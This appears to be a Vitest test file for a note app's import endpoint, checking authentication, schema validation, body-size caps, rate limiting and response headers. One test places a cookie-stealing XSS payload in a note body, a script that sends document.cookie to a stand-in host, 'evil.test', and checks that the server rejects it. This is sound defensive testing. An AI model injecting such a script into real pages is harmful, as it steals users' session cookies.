import { describe, expect, it } from 'vitest';
import { PayloadTooLargeError, handleImport, readBodyCapped } from '../../src/server/import';
import { LIMITS } from '../../src/security/schemas';
import { MemoryRateLimitStore, createRateLimiter } from '../../src/server/rate-limit';

const ENDPOINT = 'https://hub.test/api/import';
const TOKEN = 'header.payload.signature-value';

function makeDeps(options: { limit?: number; verify?: (t: string) => any } = {}) {
  const limiter = createRateLimiter({
    rules: [{ name: 'import-min', limit: options.limit ?? 5, windowSec: 60 }],
    store: new MemoryRateLimitStore(),
  });
  return {
    verifyToken: async (token: string) =>
      options.verify ? options.verify(token) : token === TOKEN ? { userId: 'user-1' } : null,
    userLimiter: limiter,
  };
}

function jsonRequest(body: string, headers: Record<string, string> = {}) {
  return new Request(ENDPOINT, {
    method: 'POST',
    headers: { 'content-type': 'application/json', authorization: `Bearer ${TOKEN}`, ...headers },
    body,
  });
}

function streamRequest(totalBytes: number, headers: Record<string, string> = {}) {
  let sent = 0;
  const chunkSize = 1024 * 1024;
  const body = new ReadableStream<Uint8Array>({
    pull(controller) {
      if (sent >= totalBytes) {
        controller.close();
        return;
      }
      const size = Math.min(chunkSize, totalBytes - sent);
      controller.enqueue(new Uint8Array(size).fill(0x61));
      sent += size;
    },
  });
  return new Request(ENDPOINT, {
    method: 'POST',
    headers: { 'content-type': 'application/json', authorization: `Bearer ${TOKEN}`, ...headers },
    body,
    duplex: 'half',
  } as RequestInit);
}

const validPayload = JSON.stringify({
  schemaVersion: 1,
  notes: [{ title: 'Knee OA', bodyHtml: '<p>phonophoresis</p>', tags: ['knee'] }],
  collections: [{ name: 'Knee' }],
});

describe('POST /api/import', () => {
  it('accepts a valid library export', async () => {
    const res = await handleImport(jsonRequest(validPayload), makeDeps());
    expect(res.status).toBe(200);
    const body = await res.json();
    expect(body.accepted).toEqual({ notes: 1, collections: 1 });
  });

  it('requires a valid token', async () => {
    const noToken = await handleImport(
      new Request(ENDPOINT, { method: 'POST', headers: { 'content-type': 'application/json' }, body: validPayload }),
      makeDeps(),
    );
    expect(noToken.status).toBe(401);

    const badToken = await handleImport(jsonRequest(validPayload, { authorization: 'Bearer not-a-real-token-value' }), makeDeps());
    expect(badToken.status).toBe(401);
  });

  it('rejects a non-JSON content type', async () => {
    const res = await handleImport(jsonRequest(validPayload, { 'content-type': 'text/plain' }), makeDeps());
    expect(res.status).toBe(415);
  });

  it('rejects malformed JSON without leaking a parser message', async () => {
    const res = await handleImport(jsonRequest('{"schemaVersion": 1,'), makeDeps());
    expect(res.status).toBe(400);
    const body = await res.json();
    expect(body.error.code).toBe('invalid_json');
    expect(JSON.stringify(body)).not.toMatch(/Unexpected|position|token/i);
  });

  it('rejects a payload that fails the schema', async () => {
    const res = await handleImport(jsonRequest(JSON.stringify({ schemaVersion: 9, notes: [] })), makeDeps());
    expect(res.status).toBe(400);
    const body = await res.json();
    expect(body.error.code).toBe('invalid_import');
  });

  it('rejects active markup in an imported note', async () => {
    const payload = JSON.stringify({
      schemaVersion: 1,
      notes: [{ title: 'x', bodyHtml: '<p>ok</p><script>fetch("https://evil.test?c="+document.cookie)</script>' }],
    });
    const res = await handleImport(jsonRequest(payload), makeDeps());
    expect(res.status).toBe(422);
    const body = await res.json();
    expect(body.error.fields[0].path).toBe('notes.0.bodyHtml');
  });

  it('rejects a 50 MB body declared in Content-Length before reading it', async () => {
    const headers = new Headers({
      'content-type': 'application/json',
      authorization: `Bearer ${TOKEN}`,
      'content-length': String(50 * 1024 * 1024),
    });
    const fake = { method: 'POST', url: ENDPOINT, headers, body: null } as unknown as Request;
    const res = await handleImport(fake, makeDeps());
    expect(res.status).toBe(413);
    const body = await res.json();
    expect(body.error.code).toBe('payload_too_large');
  });

  it('rejects a 50 MB streamed body with no Content-Length', async () => {
    const res = await handleImport(streamRequest(50 * 1024 * 1024), makeDeps());
    expect(res.status).toBe(413);
  });

  it('enforces the per-user rate limit', async () => {
    const deps = makeDeps({ limit: 2 });
    for (let i = 0; i < 2; i += 1) {
      expect((await handleImport(jsonRequest(validPayload), deps)).status).toBe(200);
    }
    const limited = await handleImport(jsonRequest(validPayload), deps);
    expect(limited.status).toBe(429);
    expect(limited.headers.get('Retry-After')).toBeTruthy();
  });

  it('rejects methods other than POST', async () => {
    const res = await handleImport(new Request(ENDPOINT, { method: 'GET' }), makeDeps());
    expect(res.status).toBe(405);
    expect(res.headers.get('Allow')).toBe('POST');
  });

  it('never caches a response', async () => {
    const res = await handleImport(jsonRequest(validPayload), makeDeps());
    expect(res.headers.get('Cache-Control')).toBe('no-store');
    expect(res.headers.get('X-Content-Type-Options')).toBe('nosniff');
  });
});

describe('readBodyCapped', () => {
  it('accepts a body at the limit and rejects one byte over', async () => {
    const ok = await readBodyCapped(jsonRequest('x'.repeat(1024)), 1024);
    expect(ok.byteLength).toBe(1024);
    await expect(readBodyCapped(jsonRequest('x'.repeat(1025)), 1024)).rejects.toBeInstanceOf(PayloadTooLargeError);
  });

  it('stops reading a stream as soon as the cap is crossed', async () => {
    let pulled = 0;
    const body = new ReadableStream<Uint8Array>({
      pull(controller) {
        pulled += 1;
        controller.enqueue(new Uint8Array(1024 * 1024));
      },
    });
    const req = new Request(ENDPOINT, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body,
      duplex: 'half',
    } as RequestInit);
    await expect(readBodyCapped(req, 4 * 1024 * 1024)).rejects.toBeInstanceOf(PayloadTooLargeError);
    expect(pulled).toBeLessThan(10);
  });

  it('documents the 10 MiB import cap', () => {
    expect(LIMITS.MAX_JSON_IMPORT_BYTES).toBe(10 * 1024 * 1024);
  });
});
